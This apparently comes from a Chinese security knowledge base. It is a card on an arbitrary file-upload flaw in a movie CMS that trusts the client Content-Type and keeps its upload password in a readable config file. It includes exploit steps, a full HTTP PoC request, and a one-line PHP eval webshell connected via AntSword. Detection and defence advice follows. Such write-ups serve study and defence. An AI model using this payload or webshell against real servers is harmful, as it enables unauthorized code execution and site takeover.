---
id: web-generic-file-upload-moviecms-mime-type-config-password-php-upload
title: 电影 CMS 上传接口只校验 $_FILES['type'] 且上传口令 tu_pass 就在 inc/aik.config.php：改 Content-Type 上传 shell.php getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: upload-mime-type-check-config-password-php-parsed-upload
tags:
- php
- file-upload
- mime-type-bypass
- content-type
- password-check
- config-leak
- webshell
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1324
  verified_at: '2026-12-16T16:22:21+08:00'
  notes: 已对照原文与图07-12核对：上传接口先校验 $_POST['pwd'] != $passwd，$passwd 为 inc/aik.config.php 的 'tu_pass' => '123456'（图08）；类型判断 in_array($file['type'][$i], $uptypes) 只看客户端 Content-Type；扩展名取 pathinfo(name) extension，落盘 $destination_folder.$i.time().'.'.$ftype。图09 Content-Type application/x-php 被拒（不允许上传这个类型文件）；图10 改 image/jpg 上传成功回显 http://192.168.0.100/tuana/tu/2019/05/01557063564.php；图11 该地址 phpinfo（PHP 5.4.45、Apache 2.0 Handler、Windows）；图12 AntSword 见 01557063564.php 19B 与 01557063715.php 29B。无版本/CVE，无 sources 字段，路径 web/generic/file-upload 合法，无比赛名；dedup2 判 new，related 为通用 Content-Type 信任/PigCMS 等不同卡，差异成立；dup-scan.json 无本篇 pair。未验证点：未实机复现。
url: /docs/web/generic/file-upload/web-generic-file-upload-moviecms-mime-type-config-password-php-upload/
draft: false
kb_aliases:
- 只校验 $_FILES type 绕过上传
- 改 Content-Type 上传 php
- tu_pass 上传口令 配置泄露
- 上传密码在配置文件
- 电影CMS 任意文件上传
---

## 一句话结论

电影 CMS 上传处理（`/tuana/tu/` 目录的 index.php）先比对 `$_POST['pwd'] != $passwd`（上传密码），该 `$passwd` 来自 `inc/aik.config.php` 的 `'tu_pass' => '123456'`；随后 `in_array($file["type"][$i], $uptypes)` 只校验 multipart 里客户端可控的 `Content-Type`（`jpg|jpeg|gif|bmp|png`），扩展名却直接取 `pathinfo($_FILES["name"][$i])` 的 extension 拼到 `$destination_folder . $i . time() . "." . $ftype`；于是上传 `phpinfo.php` 时把 multipart 的 `Content-Type: application/x-php` 改成 `image/jpg` 即绕过类型检查，文件按原扩展名 `.php` 落盘到 `/tu/2019/05/0<time>.php`（响应回显“文件地址”），访问即执行，换成一句话即可用蚁剑连接 getshell。

## 原理

- **上传口令**：`if($_POST['pwd'] != $passwd){ echo '<script>alert("您没有权限")</script>'; exit; }`——`$passwd`（即 `$tu_pass`）明文写在 `inc/aik.config.php`（原文 `'tu_pass' => '123456'`，同一文件还含 `admin_email`、`vip_month` 等站点配置），而 `inc/` 目录配置可被下载/泄露（或常见默认值 123456），因此“需要密码”不构成防护。
- **类型检查用错字段**：`if(!in_array($file["type"][$i], $uptypes)) { echo '<font color=red>不能上传此类型文件！</font>'; exit; }`——`$_FILES[...]['type']` 取自 multipart 各 part 的 `Content-Type:` 头，完全由客户端决定；`uptypes` 只有 jpg/jpeg/gif/bmp/png。
- **扩展名未校验**：`$ftype=$pinfo[extension]`（`pathinfo($file["name"][$i])`），没有黑名单/白名单；`$destination = $destination_folder.$i.time().".".$ftype;`，`$i` 为 0 起序号、`time()` 秒级时间戳（可预测/可暴力列目录），落盘名形如 `0<unix时间戳>.php`，位于 Web 可访问的 `/tu/2019/05/`。
- **其它检查**：`is_uploaded_file()`、`$max_file_size < $file["size"][$i]`、`if(!file_exists($destination_folder)) mkdir(...,0777,true)`；`getimagesize($filename)` 的结果没有用于拦截（不要求真正图片）。
- **原文验证链**：先传 `phpinfo.php` 用 `Content-Type: application/x-php` → 页面“不能上传此类型文件！”；改 `Content-Type: image/jpg` → 200 返回上传地址 `http://192.168.0.100/tuana/tu/2019/05/01557063564.php`，访问见 phpinfo（PHP 5.4.45 / Windows / Apache）；再传一句话 `01557063715.php`（29B）→ AntSword 连接成功 getshell。

## 触发条件

- 目标为该电影 CMS，上传入口（`/tuana/tu/`）可访问；
- 能读到或猜到上传口令（`inc/aik.config.php` 的 `tu_pass`，如 `123456`）填入 `pwd` 字段；
- 上传 PHP 代码用 `upfile[0]` 字段，`Content-Type` 可改；
- 上传目录位于 Web 可访问路径且 Apache/nginx 将 `.php` 交 PHP 解析；目标未禁用上传目录脚本执行。

## 利用步骤

1. 访问上传页/抓包（POST `/tuana/tu/`，multipart 字段 `upfile[0]` 文件 + `pwd` 口令）；
2. 在 `inc/aik.config.php` 读配置得 `tu_pass`（原文 123456），或试默认值；
3. 先直接上传 `phpinfo.php`，Content-Type `application/x-php` → 返回“不能上传此类型文件！”；
4. Burp 改该 part 的 `Content-Type: image/jpg` 重放 → 响应含“上传成功”与“文件地址: http://192.168.0.100/tuana/tu/2019/05/0<timestamp>.php”；
5. 访问该地址看到 phpinfo（确认执行）；
6. 上传 `<?php @eval($_POST['x']);?>` 的 `.php`（同样改 Content-Type），按回显地址访问，用蚁剑/菜刀连接即 getshell。

## PoC

```http
POST /tuana/tu/ HTTP/1.1
Host: 192.168.0.100
Cookie: PHPSESSID=<会话>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="upfile[0]"; filename="phpinfo.php"
Content-Type: image/jpg

<?php phpinfo();?>
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="pwd"

123456
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

响应回显 `文件地址：http://192.168.0.100/tuana/tu/2019/05/01557063564.php`；原文同法传一句话得到 `01557063715.php`，蚁剑连接成功。

## 变体与关联

- **只校验 `$_FILES['type']` 的同类上传**：[[web-generic-file-upload-pichome-avatar-uploading-mime-trust-md5uid-path]]（PicHome 改 Content-Type 传 .php，落盘 md5(uid)）、[[web-generic-file-upload-pigcms-flashupload-content-type-filename-php]]（Content-Type 伪装 flash + 后缀取文件名）。
- **上传口令/密码写配置**：类似 [[web-php-joomla-api-config-application-public-db-credential-leak]] 的配置泄露思路；本 CMS `inc/aik.config.php` 的 `tu_pass` 应视为公开。
- **可预测文件名**：`0<time()>.php` 秒级可枚举，见 [[web-generic-file-upload-extension-zero-check]] 家族。
- **后置 getshell**：上传 `.php` 被解析；若目标禁用上传目录 PHP 可换 `.phtml/.php5` 等看解析配置。

## 检测与防御

- 用 `finfo`/`getimagesize`/exif 判真实类型 + 扩展名白名单（且重命名成随机名 + 不可执行扩展名），放到 Web 根外经下载接口鉴权读取；上传目录 `php_flag engine off` / nginx 不解析；
- 上传口令不要硬编码在前台可读配置，改为后台鉴权+CSRF；
- 不信任 `$_FILES['type']`，只信服务端 MIME 检测结果；
- 检测：上传请求中 `Content-Type`（part 级）与扩展名不一致（image/* + .php）；落地目录出现 `.php` 新文件、随后被访问或蚁剑流量；Web 进程写 Web 目录；
- 审计要点：grep `in_array(.*\["type"\])`、`pathinfo(` 扩展名与 `move_uploaded_file`。
